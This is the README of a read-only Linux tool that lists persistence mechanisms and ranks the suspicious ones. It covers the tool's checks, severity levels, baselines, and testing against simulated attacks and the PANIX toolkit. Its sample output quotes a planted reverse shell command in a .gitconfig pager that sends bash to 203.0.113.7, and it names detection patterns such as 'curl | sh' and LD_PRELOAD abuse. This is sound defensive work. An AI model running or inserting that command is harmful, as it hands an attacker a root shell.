# yantra

yantra lists every place on a Linux system where code is set up to run
again on its own, and puts the ones that look planted at the top. It covers
cron and systemd, shell and program startup files, SSH, PAM, NSS, the dynamic
linker, kernel helpers and modules, event hooks, daemons that run commands,
D-Bus and polkit, package-manager hooks, replaced system programs, setuid
files, containers and web shells. It is one static binary with no
dependencies. It only reads, and it works the same on a live host and on a
mounted disk image.

```
$ sudo yantra --root /tmp/yantra-sim.Xr2k9Q/root
...
CRITICAL git runs a configured command (root) [T1546]
         /root/.gitconfig:2
         pager = nohup bash -c "bash -i >& /dev/tcp/203.0.113.7/9006 0>&1" >/dev/null 2>&1 & ${PAGER:-less}
         - bash /dev/tcp or /dev/udp redirection (reverse shell pattern)
         - interactive shell started from a non-interactive location
...
HIGH     name service module cache2 (passwd) [T1556]
         /etc/nsswitch.conf:7
         cache2
         - /lib/x86_64-linux-gnu/libnss_cache2.so.2 is loaded into every program that resolves passwd (sshd, login, sudo, cron) and no package ships it
...
HIGH     library in a glibc-hwcaps directory: libc.so.6 [T1574.006]
         /lib/x86_64-linux-gnu/glibc-hwcaps/x86-64-v3/libc.so.6
         libc.so.6
         - loaded instead of /lib/x86_64-linux-gnu/libc.so.6 by every program on CPUs that support x86-64-v3; no package ships it
...
HIGH     kernel pipes core dumps to /usr/local/bin/.crash [T1546]
         /etc/sysctl.d/99-crash.conf:1
         kernel.core_pattern=|/usr/local/bin/.crash %p %s
         - the kernel runs this program as root every time any process crashes
         - runs /usr/local/bin/.crash from a hidden path component (.crash)
```

That output is an excerpt from the bundled attack simulation, not from a
real incident.

## Why

When you are handed a box at 2am, or a disk image, you want a list of
everything that will run on its own, with the odd entries first. Signature
scanners miss anything new, and agent-based tools need a server before they
tell you anything. yantra works in a way you can check by hand:

- Every entry is reported, not just alerts. A clean Ubuntu 24.04 host gives
  about 300 entries, all `info`. That inventory is what makes baselines work.
- Files are checked against the package manager. A `pam_unix.so` or
  `/usr/bin/cat` that no longer matches the checksum its package recorded is
  a stronger signal than any pattern. The dpkg, apk, pacman and rpm
  databases (SQLite, ndb and Berkeley DB) are read straight from the
  target's disk, with no package tools needed.
- Each reason is a plain sentence saying what the entry does and why it
  matters, and each entry carries its MITRE ATT&CK technique.
- It models what the system actually does, not what the files look like.
  sudo ignores `sudoers.d` files with a dot in their name, Debian's run-parts
  skips `cron.daily/backup.sh`, `/etc/profile` only sources `*.sh`, a unit
  linked to `/dev/null` is masked, and a `.pth` file runs only its `import`
  lines. yantra accounts for all of these, so it neither misses live entries
  nor raises alarms about dead ones.

## Install

Download a binary from the releases page (`yantra-linux-amd64` or
`yantra-linux-arm64`), then check it:

```
sha256sum -c SHA256SUMS --ignore-missing
gh attestation verify yantra-linux-amd64 --repo ashvinctrl/yantra
```

The second command checks GitHub's signed build provenance, which proves the
binary was built by this repository's release workflow from the tagged
source.

Or build it with Go 1.22 or newer:

```
go install github.com/ashvinctrl/yantra/cmd/yantra@latest
```

The binary is static (`CGO_ENABLED=0`), so you can copy it to a host that has
no Go, no Python and no package manager.

## Use

```
sudo yantra                          # scan this host, show low and above
sudo yantra --min-severity info      # the full inventory
sudo yantra -v                       # add owner, mtime, sha256, package status
sudo yantra --fast                   # skip the slower checks (binaries, privfiles, webshell)
sudo yantra --format json -o host.json
yantra --root /mnt/evidence          # a mounted image or extracted container filesystem
yantra checks                        # list the checks
```

On the WSL Ubuntu test system a full scan took 1 to 6 seconds (most of it
hashing system programs, faster once they are in the page cache) and
`--fast` took about 0.2 seconds.

Run it as root. As a normal user it still runs, but it cannot read
`/etc/shadow`, sudoers, other users' homes or other users' processes, and it
says so at the end of the report instead of implying those areas are clean.

### Baselines

Take a baseline when the host is known good, then compare later:

```
sudo yantra --format json -o /var/lib/yantra/baseline.json
...
sudo yantra diff /var/lib/yantra/baseline.json --fail-on low
```

The diff shows entries that were added, removed or changed. Changed means
the line itself, or any file it refers to, now has a different hash, mode or
owner. Entries are identified by what they are (check, file and the entry's
normalised text), not by line number, so inserting a comment above a cron
job does not make the job look new. The account databases are inventory
entries too, so a new account or a changed password shows up in the diff.
Two saved reports can be compared without scanning:
`yantra diff old.json new.json`.

### Exit codes

| code | meaning |
| ---- | ------- |
| 0 | scan finished; nothing at or above `--fail-on` (default: never fail) |
| 1 | at least one entry (or, in `diff`, one added or changed entry) at or above `--fail-on` |
| 2 | usage error or the scan could not run |

## What it checks

| check | covers | ATT&CK |
| ----- | ------ | ------ |
| cron | `/etc/crontab`, `cron.d`, user spools (Debian, RHEL, SUSE paths), anacron, `cron.{hourly,daily,weekly,monthly}` | T1053.003 |
| systemd | units enabled through `.wants`/`.requires`/`.upholds`, admin units, vendor units no package owns, drop-ins, timers, path and socket units (scored through the service they start), generators, per-user units | T1543.002, T1053.006 |
| shell | `/etc/profile`, `profile.d/*.sh`, bash/zsh/fish/csh startup files for the system and every home, `/etc/environment`, `pam_env`; `LD_PRELOAD`, `LD_AUDIT`, `BASH_ENV` and `bind -x` set there | T1546.004 |
| ssh | `authorized_keys` for every account using the real `AuthorizedKeysFile`, forced commands, `AuthorizedKeysCommand`, `sshrc` and `~/.ssh/rc`, `SSHD_OPTS` set outside `sshd_config`, client `LocalCommand`, `KnownHostsCommand` and `Match exec` | T1098.004, T1546 |
| accounts | extra UID 0 accounts, empty or inline password hashes, system accounts that can log in, members of sudo, wheel, docker, lxd, disk and shadow | T1136.001, T1078.003 |
| sudo | every rule and risky default (`env_keep` of `LD_PRELOAD`, `!env_reset`), includes followed the way sudo does, plugins loaded from `sudo.conf` | T1548.003 |
| pam | every module each stack loads, checked against its package; `pam_exec` (and `expose_authtok`); `pam_permit` as `sufficient` | T1556.003 |
| nss | every module `nsswitch.conf` makes programs load, checked against its package | T1556 |
| linker | `ld.so.preload`, library search paths, glibc-hwcaps libraries that override the normal copy | T1574.006 |
| kmod | modules loaded at boot and whether a kernel provides them, `modprobe.d` install/remove hooks; live: loaded modules with no file on disk, taint flags | T1547.006 |
| kernel | `kernel.core_pattern` pipes, `kernel.modprobe` and hotplug helpers, binfmt_misc interpreters (including the credentials flag); live: the running values and pinned BPF objects | T1546 |
| udev | `RUN` and `PROGRAM` keys in rules files | T1546.017 |
| boot | `rc.local`, `init.d`, `update-motd.d`, NetworkManager dispatcher, kernel command line (`init=`, security switches), mount helpers that `fstab` makes root run, `tmpfiles.d` lines that write files at boot | T1037, T1542 |
| hooks | ACPI events, DHCP client hooks, ifupdown and networkd-dispatcher, kernel install hooks, systemd sleep/shutdown hooks and environment generators, X session and display manager scripts, dracut and initramfs-tools, CA certificate hooks, `adduser.local`, CUPS backends, `needrestart`, `grub.d`, logrotate scripts | T1546, T1037 |
| daemons | inetd and xinetd services (bind shells), TCP wrappers `spawn`/`twist`, snmpd `extend`/`pass`, rsyslog `omprog`, syslog-ng `program()`, auditd plugins, fail2ban actions, Samba scripts, Postfix pipes, mail aliases and `.forward`, NFS exports without root squashing | T1546, T1543 |
| dbus | activatable D-Bus services (system services run as root) and system bus policies | T1543 |
| polkit | JavaScript rules and local authority grants that allow actions without a password | T1548 |
| autostart | XDG autostart entries for the system and every user | T1547.013 |
| apps | commands run by git (`fsmonitor`, `pager`, `hooksPath`, aliases), vim, tmux, screen, gdb and readline startup files, git hooks in home directories, bash completion, `~/.lessfilter`, `/etc/skel` | T1546 |
| python | `.pth` files with `import` lines and `sitecustomize`/`usercustomize` in every site directory | T1546 |
| at | pending at jobs | T1053.002 |
| pkghooks | apt and dpkg invoke hooks, pacman hooks, dnf and yum plugins, apk commit hooks | T1546 |
| containers | Docker containers with a restart policy (they come back at every boot), privileged or host-mounting ones, Podman quadlets | T1610 |
| webshell | PHP, JSP, ASP and CGI files in web roots that run code or commands taken from the request | T1505.003 |
| binaries | every program in the system bin directories and the core shared libraries checked against the package database; moved-aside originals; `/etc/alternatives` targets; `/usr/local/bin` programs that shadow system ones | T1554, T1574 |
| privfiles | setuid and setgid files and file capabilities anywhere on the root filesystem; setuid copies of shells are recognised by hash, so renaming does not hide them | T1548.001 |
| process | live only: programs running from deleted files, memfd or temp directories, `LD_PRELOAD` in the environment, executable mappings of deleted or temp-dir libraries | |

Every command found in these places goes through the same scoring. The text
is matched against rules for reverse shells, download-and-execute,
encoded payloads, `LD_PRELOAD`, credential-capturing aliases, history
tampering and similar. Every absolute path in the command is then checked.
Is it in a temp directory or a hidden directory? Is it world-writable, or
owned by a non-root user while root runs it? Does a package own it, and does
it still match? For scripts, yantra also reads what they contain.

## Severity

| level | meaning | example |
| ----- | ------- | ------- |
| critical | almost never legitimate | reverse shell in cron, `pam_permit` as `sufficient`, setuid copy of bash |
| high | needs an explanation | modified package file, `curl \| sh` in a unit, unpackaged NSS module, polkit rule that allows everything |
| medium | unusual, often legitimate | unpackaged file in a vendor directory, `NOPASSWD: ALL`, `no_root_squash` export |
| low | worth a glance | `@reboot` job, `~/.ssh/rc`, a hook no package ships |
| info | inventory; nothing stood out | stock cron jobs, enabled units shipped by packages |

Text shipped by a package and still matching its checksum is not run through
the text rules: on such files the integrity check is the signal. That is what
keeps a stock install quiet.

## Accuracy

The tests run on every change (see `.github/workflows/ci.yml`):

- Unit and fixture tests build small fake root filesystems with dpkg, apk,
  pacman and rpm databases and assert exact results. The rpm fixtures are
  generated by `internal/pkgdb/testdata/gen.py` and cover SQLite with
  overflow pages and an uncheckpointed write-ahead log, ndb and Berkeley DB.
- `scripts/attack-sim.sh` plants 90 persistence techniques in an overlay of
  the host's real root filesystem (in CI, GitHub's Ubuntu 26.04 runner), inside a private mount namespace with a
  tmpfs upper layer, so the host is never modified. It then scans the overlay
  and fails if any technique is missed or if anything not planted rises to
  `low` or above.
- The parsers that read attacker-controlled files (SSH keys, PAM lines,
  capabilities, commands, the SQLite, ndb, Berkeley DB and rpm header
  readers) and the `--root` symlink resolution are fuzzed. The resolution
  fuzzer checks that no symlink layout can make a path resolve outside the
  root.

```
sudo ./scripts/attack-sim.sh ./yantra
...
90/90 techniques detected, 0 unexpected findings
```

### Measured against PANIX

[PANIX](https://github.com/Aegrah/PANIX) is an open-source toolkit that
installs Linux persistence for detection testing. All 87 of its modules
(commit `ef21711d772c`) were run one after another in a sealed sandbox on
Ubuntu 24.04, with yantra scanning after each one
([`scripts/panix-bench`](scripts/panix-bench)):

| result | modules |
| ------ | ------- |
| flagged at `low` or above | 74 |
| visible only in a baseline diff | 3: `authorized-keys` and `ssh-key` add an ordinary SSH key for root, `password-change` changes a password hash |
| left nothing behind | 1: `sudo-plugin` (PANIX rolled itself back when its sudo check failed) |
| only start a process | 2: `bind-shell` and `reverse-shell` write nothing to disk |
| could not run in the sandbox | 7: `lkm` and `rootkit` build a kernel module, `ebpf` loads BPF, `modprobe-sysctl` and `shadow-suid` write `/proc`, `modprobe` needs a running atd, `malicious-container` needs a Docker daemon |

Every module that left persistence on disk was either flagged or shows in
`yantra diff`. The first runs missed two: a vim plugin that starts a hidden
payload through `system('/bin/bash -c "..."')`, and a PHP shell that copies
the request into a variable before passing it to `system()`. Both are fixed
and covered by tests. The attack simulation above plants an equivalent of
each module, so this coverage is also checked on every change.

Stock systems yantra has been run against, and what it reported at `low` or
above:

| system | package db | result |
| ------ | ---------- | ------ |
| Ubuntu 24.04 (WSL, live) | dpkg | nothing |
| Ubuntu 24.04, Debian 12 and 13, Arch, Fedora 43, Rocky 8 and 9, Alma 8 (linuxcontainers.org cloud images) | dpkg, pacman, rpm (SQLite and Berkeley DB) | only the `lxc` systemd generator the image builder places in `/etc`, which is exactly the kind of unpackaged boot hook yantra should surface |
| Ubuntu 26.04 (linuxcontainers.org cloud image) | dpkg | the same generator, and two enabled links to `chrony.service` left behind when the image builder removed chrony |
| openSUSE Tumbleweed | rpm (ndb) | the same generator, and an enabled unit whose file the image builder removed |
| Alpine 3.21 | apk | `/etc/init.d/localmount`, which the image builder edited, reported as differing from its package |

On the rpm images, appending one byte to `/usr/bin/ls` turned it into a
`high` "differs from the copy shipped by package coreutils" finding for each
database format.

## Limits

- On a live host yantra trusts the kernel. A kernel rootkit can hide files
  and processes from any userland tool. For a host you suspect at that level,
  image the disk and scan the image with `--root` from a clean machine.
- The text rules are heuristics. They are tuned to stay quiet on stock
  systems and to catch the forms used in real intrusions and red-team
  tooling, but someone who knows them can write around them. The package
  check and the baseline diff do not depend on recognising the payload, so
  use them too.
- The `binaries` check verifies the system bin directories and a list of
  core libraries, not every file on the system.
- Container stores (`/var/lib/docker`, `/var/lib/containerd`), snaps, `/mnt`,
  `/media`, and network or virtual filesystems are not walked for setuid
  files. Scan a container's filesystem with `--root` instead.

## Development

```
go test ./...                                   # unit and fixture tests
go test -run '^$' -fuzz FuzzResolve ./internal/fsroot/
CGO_ENABLED=0 go build -o yantra ./cmd/yantra
sudo ./scripts/attack-sim.sh ./yantra           # Debian or Ubuntu, as root
```

Each check is one function in `internal/checks` registered in
`registry.go`. Locations that are "a directory whose files something runs"
or "a config file in which some keys name a command" are table entries
(`hookSpec` and `configSpec` in `engine.go`), so most new locations need no
new code. A new check needs a fixture test and, if it is a persistence
technique, a planted case in the attack simulation.

## License

MIT
